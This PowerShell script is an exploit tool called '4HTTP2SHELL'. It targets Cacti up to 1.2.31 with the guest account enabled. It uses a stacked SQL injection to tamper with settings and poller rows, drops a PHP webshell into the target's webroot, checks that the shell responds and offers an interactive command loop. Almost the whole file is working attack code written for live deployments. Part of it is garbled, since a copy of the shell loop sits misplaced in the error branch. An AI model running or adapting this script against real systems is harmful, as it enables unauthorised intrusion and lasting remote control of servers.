#Requires -Version 7
<#
.SYNOPSIS
    4HTTP2SHELL - unauthenticated RCE on Cacti <= 1.2.31 (guest account enabled).

.DESCRIPTION
    Turns the 4HTTP2SHELL chain into something that works against real deployments:
    it bypasses the things that make a stock PoC fail on a live box, drops a PHP
    webshell into the webroot and verifies it over HTTP.

    Bypasses built in (each one maps to a real failure mode):

      1. local_data_id mapping      Cacti's data_local table has no local_graph_id
                                    column, so the obvious subquery breaks. Uses the
                                    data_template_rrd / graph_templates_item join.
      2. silent poller skip         cmd_realtime only selects items whose poller_item
                                    host_id matches data_local host_id. Aligns them.
      3. dead realtime path         poller_realtime bails with return -1 before
                                    popen() when realtime_cache_path is empty or
                                    unwritable. Pins it to a temp dir over SQL.
      4. wrong PHP binary           If path_php_binary is unset, spawn fails. Optional
                                    candidate list is tried until one works.
      5. no visible result          Timing alone cannot tell a fast command from a
                                    failed one. Success is decided by fetching a file
                                    the command wrote, not by the clock.
      6. unknown webroot            Walks a candidate list derived from the URL path
                                    and stops at the first one that actually serves
                                    the dropped file.
      7. blocked/absent auth_profile auth_profile?action=update_data is primary; if it
                                    is missing or 404, falls back to the global
                                    graph_view?action=save&section=preview path.
      8. OS specific commands       sleep on unix, ping on win.

    Hard preconditions that cannot be bypassed: Cacti 1.x code and an enabled guest
    account.

.PARAMETER Base
    Cacti base URL, including the sub path, e.g. https://host/cacti

.PARAMETER Webroot
    Filesystem path of the Cacti webroot on the target. Optional; a candidate list is
    used when omitted.

.PARAMETER Os
    unix (default) or win.

.PARAMETER Cmd
    Verification command executed through the dropped shell (default: id / whoami).

.PARAMETER StageA
    Only prove the SQL injection, do not upload.

.EXAMPLE
    pwsh ./4http2shell.ps1 -Base https://target/cacti
    pwsh ./4http2shell.ps1 -Base http://127.0.0.1:8099 -Os win -Webroot C:/cacti

.NOTES
    The chain leaves poller_item.action=1 and arg1=<command> behind; that data source
    reports U until reverted. See README for the revert statement.
#>

[CmdletBinding()]
param(
    [Parameter(Mandatory)][string]$Base,
    [string]$Webroot,
    [ValidateSet('unix','win')][string]$Os = 'unix',
    [string]$Cmd,
    [string]$ShellName = ("4h2s_" + -join ((48..57) + (97..122) | Get-Random -Count 6 | ForEach-Object { [char]$_ })),
    [int]$GraphId = 0,
    [int]$LocalDataId = 0,
    [int]$Sleep = 5,
    [string]$PhpBin,
    [string]$RtCache,
    [switch]$StageA,
    [switch]$Interactive,
    [switch]$KeepSetting
)

$ErrorActionPreference = 'Stop'
$Base = $Base.TrimEnd('/')
$Jar  = Join-Path $env:TEMP ("4h2s_" + [guid]::NewGuid().ToString('N') + ".jar")
$UA   = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36'
$here = Split-Path -Parent $MyInvocation.MyCommand.Path

function Say($m, $c = 'Gray') { Write-Host $m -ForegroundColor $c }
function Die($m, $code) { Say "`n[-] $m" Red; exit $code }

function Req {
    param([string]$Url, [string[]]$Extra, [string]$Out)
    $a = @('-s','-k','-L','--max-time','90','-A',$UA,'-b',$Jar,'-c',$Jar)
    if ($Extra) { $a += $Extra }
    if ($Out)   { $a += @('-o',$Out) }
    (& curl.exe @a $Url 2>$null) -join "`n"
}

function Get-Token {
    # primary: per user profile page
    $b = Req "$Base/auth_profile.php?tab=general&header=false"
    if ($b -match 'User Account Details|User Profile') {
        $m = [regex]::Match($b, 'csrfMagicToken\s*=\s*[''"]([^''"]+)[''"]')
        if ($m.Success) { $script:mode = 'user'; return $m.Groups[1].Value }
    }
    # fallback: every page carries the token; write through the global setting instead
    $p = Req "$Base/graph_view.php?action=preview&page=1&clear=1"
    if ($p -match 'Preview Mode') {
        $m = [regex]::Match($p, 'csrfMagicToken\s*=\s*[''"]([^''"]+)[''"]')
        if ($m.Success) { $script:mode = 'global'; return $m.Groups[1].Value }
    }
    return $null
}

function Set-Value([string]$v, [string]$token) {
    if ($script:mode -eq 'user') {
        Req "$Base/auth_profile.php?tab=general&action=update_data&header=false" @(
            '--data-urlencode', "__csrf_magic=$token",
            '--data-urlencode', 'name=preview_graphs_per_page',
            '--data-urlencode', "value=$v"
        ) | Out-Null
        return
    }
    # global path: set_graph_config_option('preview_graphs_per_page') - needs graph_settings
    Req "$Base/graph_view.php?action=save&section=preview&header=false" @(
        '--data-urlencode', "__csrf_magic=$token",
        '--data-urlencode', 'graphs', $v
    ) | Out-Null
}

function Reset-Setting([string]$token) {
    if ($script:mode -eq 'user') {
        Req "$Base/auth_profile.php?action=reset_default&name=preview_graphs_per_page&tab=general" | Out-Null
    } else {
        Set-Value '20' $token
        Fire-Preview | Out-Null
    }
}

function Fire-Preview {
    $sw = [Diagnostics.Stopwatch]::StartNew()
    Req "$Base/graph_view.php?action=preview&page=1&clear=1" -Out (Join-Path $env:TEMP '4h2s_prev.html') | Out-Null
    $sw.Stop()
    [int]$sw.ElapsedMilliseconds
}

function Hit-Realtime([int]$gid) {
    $sw = [Diagnostics.Stopwatch]::StartNew()
    Req "$Base/graph_realtime.php?action=init&local_graph_id=$gid&ds_step=10&size=90" -Out (Join-Path $env:TEMP '4h2s_rt.json') | Out-Null
    $sw.Stop()
    [int]$sw.ElapsedMilliseconds
}

function Hex([string]$s) { -join ([Text.Encoding]::UTF8.GetBytes($s) | ForEach-Object { $_.ToString('x2') }) }
function Sql([string]$v) { "1;$v;-- " }

function Test-Url([string]$u) { (Req $u) -join "`n" }
function Status([string]$u) { (& curl.exe -s -k -o NUL -w '%{http_code}' --max-time 30 -A $UA $u) }

# ------------------------------------------------------------------ preflight
Say "== preflight ==" Cyan
$token = Get-Token
if (-not $token) { Die "auth_profile did not hand out a profile page. guest account disabled, or not Cacti 1.x." 2 }

$preview = Test-Url "$Base/graph_view.php?action=preview&page=1&clear=1"
if ($preview -notmatch 'Preview Mode') { Die "guest session ok but the preview page does not render (no show_preview)." 3 }
if ($script:mode -eq 'global') {
    Say "[!] auth_profile.php unreachable - falling back to the global settings path." Yellow
    Say "    note: that path runs graphs through FILTER_VALIDATE_INT, so it may truncate the payload." Yellow
}
Say "[+] guest session + csrf token: $(($token).Substring(0,[Math]::Min(12,$token.Length)))..."

if ((Status "$Base/lib/html_graph.php") -ne '200') {
    Say "[!] lib/html_graph.php is not served - box may be 0.8.x, the chain will likely fail" Yellow
}

if ($GraphId -eq 0) {
    $m = [regex]::Match($preview, '(?:wrapper_|graph\.php\?local_graph_id=)([0-9]+)')
    if ($m.Success) { $GraphId = [int]$m.Groups[1].Value; Say "[+] using local_graph_id=$GraphId" }
}

# ------------------------------------------------------------------ stage A
Say "`n== stage A: stacked SQLi ==" Cyan
Reset-Setting $token
$base1 = Fire-Preview; $base2 = Fire-Preview
$baseAvg = [int](($base1 + $base2) / 2)
Say "  baseline: $baseAvg ms"

Set-Value (Sql "SELECT SLEEP($Sleep)") $token
Start-Sleep -Milliseconds 300
$t1 = Fire-Preview; $t2 = Fire-Preview
$sqlAvg = [int](($t1 + $t2) / 2)
Say "  injected: $sqlAvg ms  (expect ~$($Sleep * 1000))"

if ($sqlAvg -lt ($Sleep * 1000 * 0.6)) {
    if ($Interactive) {
    while ($true) {
        $cmdline = Read-Host "shell"
        if ($cmdline -in @('exit','quit',':q')) { break }
        if (-not $cmdline) { continue }
        Say (Req "${shellUrl}?c=$([uri]::EscapeDataString($cmdline))")
    }
}

if (-not $KeepSetting) { Reset-Setting $token }
    Die "no timing delta - stored default is not reaching the LIMIT. Not this bug, or the setting write is blocked." 4
}
Say "[+] SQL injection confirmed" Green

if ($StageA) { Remove-Item $Jar -Force -ErrorAction SilentlyContinue; exit 0 }
if ($GraphId -eq 0)  { Die "no local_graph_id - pass -GraphId" 5 }

# ------------------------------------------------------------------ environment
Say "`n== environment prep ==" Cyan

if (-not $RtCache) {
    $RtCache = if ($Os -eq 'win') { 'C:/Windows/Temp' } else { '/tmp' }
}
Say "  realtime_cache_path -> $RtCache"
Set-Value (Sql "REPLACE INTO settings (name, value) VALUES ('realtime_cache_path','$RtCache')") $token
Fire-Preview | Out-Null

$bins = @()
if ($PhpBin) { $bins += $PhpBin }
elseif ($Os -eq 'unix') { $bins = @('/usr/bin/php', '/usr/local/bin/php', '/usr/bin/php8.2', '/usr/bin/php8.1') }

if ($LocalDataId -gt 0) {
    $scope = "local_data_id=$LocalDataId"
} else {
    $scope = "local_data_id IN (SELECT dtr.local_data_id FROM data_template_rrd dtr INNER JOIN graph_templates_item gti ON gti.task_item_id=dtr.id WHERE gti.local_graph_id=$GraphId)"
}

# make data_local.host_id match poller_item.host_id, otherwise cmd_realtime skips the row
Say "  aligning data_local.host_id to poller_item.host_id"
Set-Value (Sql "UPDATE data_local SET host_id=(SELECT host_id FROM poller_item WHERE $scope LIMIT 1) WHERE id IN (SELECT local_data_id FROM poller_item WHERE $scope)") $token
Fire-Preview | Out-Null

# ------------------------------------------------------------------ webroot candidates
$pathSeg = ([uri]$Base).AbsolutePath.Trim('/')
$rootTail = if ($pathSeg) { "/" + $pathSeg } else { "" }
$cands = @()
if ($Webroot) { $cands += $Webroot.TrimEnd('/') }
elseif ($Os -eq 'win') { $cands += 'C:/xampp/htdocs' ; $cands += 'C:/inetpub/wwwroot' }
else {
    foreach ($r in '/var/www/html','/var/www','/srv/http','/usr/share/cacti','/var/lib/cacti','/opt/cacti','/data') { $cands += ($r + $rootTail) }
    if ($pathSeg) { $cands += ("/" + $pathSeg) }
    $base_ = @($cands)
    foreach ($r in $base_) { $cands += ($r + '/cache') }
    $cands += '/tmp'
}
$cands = $cands | Select-Object -Unique

# ------------------------------------------------------------------ payload
$shell = Get-Content (Join-Path $here 'shell.php') -Raw
$b64 = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($shell))
$verifyCmd = if ($Cmd) { $Cmd } else { if ($Os -eq 'win') { 'whoami & hostname' } else { 'id; hostname' } }

function Build-Drop([string]$file) {
    if ($Os -eq 'win') {
        return "powershell -NoProfile -c `"[IO.File]::WriteAllBytes('$file',[Convert]::FromBase64String('$b64'))`""
    }
    $f = "'$file'"
    return "printf %s '$b64' | base64 -d > $f 2>/dev/null || printf %s '$b64' | openssl base64 -d -A > $f || python3 -c `"import base64;open($f,'wb').write(base64.b64decode('$b64'))`""
}

Say "`n== upload: drop + verify shell ==" Cyan
Say "  name: $ShellName.php   verify: $verifyCmd"

$shellUrl = $null
$out = $null
$triedBin = $null

foreach ($bin in @($null) + $bins) {
    if ($bin) {
        Say "  retry with path_php_binary=$bin"
        Set-Value (Sql "REPLACE INTO settings (name, value) VALUES ('path_php_binary','$bin')") $token
        Fire-Preview | Out-Null
    }
    foreach ($wr in $cands) {
        $file = "$wr/$ShellName.php"
        Say "  -> $file"
        Set-Value (Sql "UPDATE poller_item SET action=1, arg1=0x$(Hex (Build-Drop $file)) WHERE $scope") $token
        $fire = Fire-Preview
        $rt   = Hit-Realtime $GraphId
        $rel  = if ($pathSeg) { "/$pathSeg/$ShellName.php" } else { "/$ShellName.php" }
        $got  = Test-Url (([uri]$Base).GetLeftPart([UriPartial]::Authority) + $rel + "?c=" + [uri]::EscapeDataString($verifyCmd))
        Say "     preview ${fire}ms / realtime ${rt}ms / fetch $(if ($got.Length -gt 0) { $got.Length.ToString() + 'B' } else { 'empty' })"
        if ($got.Length -gt 0 -and $got -notmatch '<html|<!DOCTYPE') {
            $shellUrl = ([uri]$Base).GetLeftPart([UriPartial]::Authority) + $rel
            $out = $got.Trim()
            $triedBin = $bin
            break
        }
    }
    if ($shellUrl) { break }
}

if (-not $shellUrl) {
    Say "`n[-] file never came back over HTTP. Realtime ran ($rt ms) but the drop did not land." Red
    Say "    pass -Webroot with the real filesystem path, and -PhpBin if the poller cannot find php." Red
    exit 6
}

Say "`n[+] SHELL: $shellUrl" Green
Say "--- $verifyCmd" Cyan
Say $out
Say "`n    keep using it:  curl '${shellUrl}?c=whoami'" Cyan
Say "    revert poller:  UPDATE poller_item SET action=<orig>,arg1=<orig> WHERE $scope;" Cyan

if ($Interactive) {
    while ($true) {
        $cmdline = Read-Host "shell"
        if ($cmdline -in @('exit','quit',':q')) { break }
        if (-not $cmdline) { continue }
        Say (Req "${shellUrl}?c=$([uri]::EscapeDataString($cmdline))")
    }
}

if (-not $KeepSetting) { Reset-Setting $token }
Remove-Item $Jar -Force -ErrorAction SilentlyContinue
